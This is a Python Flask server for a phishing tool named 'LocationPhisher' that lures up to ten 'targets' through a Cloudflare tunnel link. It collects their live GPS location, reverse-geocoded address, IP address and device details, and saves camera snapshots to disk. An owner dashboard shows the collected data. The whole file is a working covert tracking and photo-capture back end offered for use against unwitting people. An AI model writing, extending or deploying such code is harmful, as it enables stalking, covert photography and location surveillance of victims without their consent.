from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
import base64
import os
import platform
import subprocess
import threading
import re
import shutil
import time
import urllib.request
import json
from datetime import datetime

app = Flask(__name__)
socketio = SocketIO(
    app,
    cors_allowed_origins="*",
    async_mode="threading",
    max_http_buffer_size=50 * 1024 * 1024
)

HOST = "0.0.0.0"
PORT = 8080
MAX_TARGETS = 10
MIN_IMAGE_BYTES = 2500

BASE_DIR = os.path.dirname(os.path.abspath(__file__))


def is_termux():
    return (
        "com.termux" in os.environ.get("PREFIX", "")
        or os.path.exists("/data/data/com.termux/files/usr")
    )


def get_html_dir():
    candidates = [
        os.path.join(BASE_DIR, "App", "file"),
        os.path.join(BASE_DIR, "app", "file"),
        BASE_DIR,
    ]
    for path in candidates:
        if os.path.exists(os.path.join(path, "index.html")):
            return path
    return os.path.join(BASE_DIR, "App", "file")


def get_photo_dir():
    termux_storage = os.path.expanduser("~/storage/shared")
    if os.path.exists(termux_storage):
        photo_dir = os.path.join(termux_storage, "DCIM", "LocationPhisher")
    elif os.path.exists("/sdcard"):
        photo_dir = "/sdcard/DCIM/LocationPhisher"
    else:
        photo_dir = os.path.expanduser("~/Pictures/LocationPhisher")

    os.makedirs(photo_dir, exist_ok=True)
    return photo_dir


HTML_DIR = get_html_dir()
PHOTO_DIR = get_photo_dir()

latest_locations = {}
latest_snaps = {}
latest_devices = {}
place_cache = {}
last_geocode_time = 0.0


def print_banner():
    banner = r"""
 _                    _   _                 _   _   _             _    
| |    ___   ___ __ _| |_(_) ___  _ __     / \ | |_| |_ __ _  ___| | __
| |   / _ \ / __/ _` | __| |/ _ \| '_ \   / _ \| __| __/ _` |/ __| |/ /
| |__| (_) | (_| (_| | |_| | (_) | | | | / ___ \ |_| || (_| | (__|   < 
|_____\___/ \___\__,_|\__|_|\___/|_| |_|/_/   \_\__|\__\__,_|\___|_|\_\
    """
    env_label = "Termux (Android)" if is_termux() else f"Linux ({platform.system()} {platform.release()})"
    print("\033[1;36m" + banner + "\033[0m")
    print(f"\033[1;32m[+] LOCATION ATTACK Server | {env_label} | Max {MAX_TARGETS} Targets\033[0m")
    print("=" * 72)


def get_client_ip():
    for header in ("CF-Connecting-IP", "X-Forwarded-For", "X-Real-IP"):
        val = request.headers.get(header)
        if val:
            return val.split(",")[0].strip()
    return request.remote_addr or "Unknown"


def resolve_location_name(lat, lon):
    global last_geocode_time
    cache_key = f"{round(lat, 3)},{round(lon, 3)}"
    if cache_key in place_cache:
        return place_cache[cache_key]

    now = time.time()
    if now - last_geocode_time < 1.2:
        return f"Lat {lat:.4f}, Lon {lon:.4f}"

    last_geocode_time = now
    try:
        url = f"https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat={lat}&lon={lon}&accept-language=en,ne"
        req = urllib.request.Request(
            url,
            headers={"User-Agent": "LocationPhisher/1.0"}
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            data = json.loads(resp.read().decode("utf-8"))
            display_name = data.get("display_name")
            if display_name:
                place_cache[cache_key] = display_name
                return display_name
    except Exception:
        pass

    return f"Lat {lat:.5f}, Lon {lon:.5f}"


def trim_dict_to_max(d, max_len):
    while len(d) > max_len:
        oldest_key = next(iter(d))
        del d[oldest_key]


def store_target_location(user_id, record):
    if user_id in latest_locations:
        del latest_locations[user_id]
    latest_locations[user_id] = record
    trim_dict_to_max(latest_locations, MAX_TARGETS)


def store_target_snap(user_id, snap_record):
    if user_id in latest_snaps:
        del latest_snaps[user_id]
    latest_snaps[user_id] = snap_record
    trim_dict_to_max(latest_snaps, MAX_TARGETS)


def store_target_device(user_id, dev_record):
    latest_devices[user_id] = dev_record
    trim_dict_to_max(latest_devices, MAX_TARGETS)


def load_html_file(filename):
    path = os.path.join(HTML_DIR, filename)
    if not os.path.exists(path):
        return f"<h3>Missing file: {filename}</h3><p>Expected at: {path}</p>", 404
    with open(path, encoding="utf-8") as f:
        return f.read(), 200


@app.route('/')
def home():
    return load_html_file('index.html')


@app.route('/dashboard')
def dashboard():
    return load_html_file('Dashboard.html')


@app.route('/snaps/<path:filename>')
def serve_snap(filename):
    return send_from_directory(PHOTO_DIR, filename)


@app.route('/api/device', methods=['POST'])
def receive_device():
    data = request.get_json(silent=True) or {}
    user_id = str(data.get('user_id', 'Target'))[:24]
    ip_addr = get_client_ip()
    ua = request.headers.get("User-Agent", "Unknown")

    dev_info = {
        "user_id": user_id,
        "ip": ip_addr,
        "device_or_platform": data.get("platform") or data.get("model_hint") or "Unknown",
        "browser": data.get("browser") or ua,
        "ram_gb": data.get("ram_gb", "N/A"),
        "storage_gb": data.get("storage_gb", "N/A"),
        "screen": data.get("screen", "N/A"),
        "language": data.get("language", "N/A"),
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    store_target_device(user_id, dev_info)

    print(
        f"\033[1;33m[i] {user_id} | IP: {ip_addr} | Device: {dev_info['device_or_platform']} "
        f"| Browser: {dev_info['browser']} | RAM: {dev_info['ram_gb']} | Storage: {dev_info['storage_gb']}\033[0m"
    )
    socketio.emit("device_info", {"device": dev_info, "active_devices": list(latest_devices.values())})
    return jsonify({"status": "ok", "ip": ip_addr})


@app.route('/api/snap', methods=['POST'])
def receive_snap():
    data = request.get_json(silent=True) or {}
    img_data = data.get('image')
    if not img_data or ',' not in img_data:
        return jsonify({"status": "error", "message": "Invalid image"}), 400

    try:
        client_id = str(data.get('client_id', 'Target'))[:24]
        shot = data.get('shot', 0)
        _, encoded = img_data.split(',', 1)
        raw_bytes = base64.b64decode(encoded)

        # Verify JPEG header and minimum size so blank/black or corrupt frames are skipped
        if len(raw_bytes) < MIN_IMAGE_BYTES or not raw_bytes.startswith(b"\xff\xd8\xff"):
            return jsonify({"status": "skipped", "message": "Frame not clear enough"}), 200

        now_str = datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:-3]
        filename = f"{client_id}_s{shot}_{now_str}.jpg"
        filepath = os.path.join(PHOTO_DIR, filename)

        with open(filepath, "wb") as f:
            f.write(raw_bytes)

        snap_info = {
            "user_id": client_id,
            "shot": shot,
            "filename": filename,
            "photo_url": f"/snaps/{filename}",
            "captured_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        store_target_snap(client_id, snap_info)

        socketio.emit("new_snap", {
            "snap": snap_info,
            "active_snaps": list(latest_snaps.values())
        })

        print(f"\033[1;35m[+] Saved: {filepath}\033[0m")
        return jsonify({"status": "ok", "photo_url": snap_info["photo_url"]})
    except Exception as e:
        print(f"\033[1;31m[-] Snap error: {e}\033[0m")
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route('/api/location', methods=['POST'])
def receive_location():
    data = request.get_json(silent=True) or {}
    lat = data.get('lat')
    lon = data.get('lon')
    accuracy = data.get('accuracy')
    user_id = str(data.get('user_id', 'Target'))[:24]
    ip_addr = get_client_ip()

    if lat is None or lon is None:
        return jsonify({"status": "error", "message": "Missing coordinates"}), 400

    lat_f = float(lat)
    lon_f = float(lon)
    place_name = resolve_location_name(lat_f, lon_f)

    record = {
        "user_id": user_id,
        "ip": ip_addr,
        "lat": lat_f,
        "lon": lon_f,
        "accuracy": accuracy,
        "place_name": place_name,
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    store_target_location(user_id, record)
    socketio.emit("live_location", {
        "record": record,
        "active_targets": list(latest_locations.values())
    })

    print(f"\033[1;32m[+] {user_id} ({ip_addr}) -> {place_name} ({lat_f:.5f}, {lon_f:.5f})\033[0m")
    return jsonify({"status": "ok", "place_name": place_name})


@app.route('/api/state', methods=['GET'])
def get_state():
    return jsonify({
        "locations": list(latest_locations.values()),
        "snaps": list(latest_snaps.values()),
        "devices": list(latest_devices.values())
    })


def watch_tunnel_output(stream, printed_flag):
    pattern = re.compile(r"https://(?!api\.trycloudflare\.com)[a-zA-Z0-9\-]+\.trycloudflare\.com")
    while True:
        line = stream.readline()
        if not line:
            break
        line_clean = line.strip()
        if any(w in line_clean.lower() for w in ("err", "fail", "unable", "refused", "timeout")):
            print(f"\033[1;33m[cloudflared] {line_clean}\033[0m")

        match = pattern.search(line_clean)
        if match and not printed_flag["done"]:
            printed_flag["done"] = True
            public_url = match.group(0)
            print("\n" + "=" * 72)
            print(f"\033[1;32m[>] Target Link (Up to {MAX_TARGETS} Users): {public_url}\033[0m")
            print(f"\033[1;34m[>] Owner Dashboard Link         : {public_url}/dashboard\033[0m")
            print("=" * 72 + "\n")


def find_cloudflared():
    candidates = [
        os.path.join(BASE_DIR, "cloudflared"),
        shutil.which("cloudflared"),
        "/data/data/com.termux/files/usr/bin/cloudflared",
        "/usr/local/bin/cloudflared",
        "/usr/bin/cloudflared",
    ]
    for path in candidates:
        if path and os.path.exists(path):
            if not os.access(path, os.X_OK):
                try:
                    os.chmod(path, 0o755)
                except Exception:
                    pass
            return path
    return None


def start_cloudflare():
    cf_bin = find_cloudflared()
    if not cf_bin:
        print("\033[1;31m[-] 'cloudflared' not found! Install it in Termux (pkg install cloudflared) or Linux.\033[0m")
        return

    cmd = [
        cf_bin,
        "tunnel",
        "--url",
        f"http://127.0.0.1:{PORT}",
        "--protocol",
        "http2",
        "--no-autoupdate",
    ]
    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1
        )
        printed_flag = {"done": False}
        threading.Thread(target=watch_tunnel_output, args=(proc.stdout, printed_flag), daemon=True).start()
        threading.Thread(target=watch_tunnel_output, args=(proc.stderr, printed_flag), daemon=True).start()
    except Exception as e:
        print(f"\033[1;31m[-] Error starting Cloudflare: {e}\033[0m")


if __name__ == '__main__':
    print_banner()
    start_cloudflare()
    print(f"\033[1;35m[*] Photo Folder : {PHOTO_DIR}\033[0m")
    print(f"\033[1;35m[*] HTML Folder  : {HTML_DIR}\033[0m")
    socketio.run(app, host=HOST, port=PORT, allow_unsafe_werkzeug=True)
    
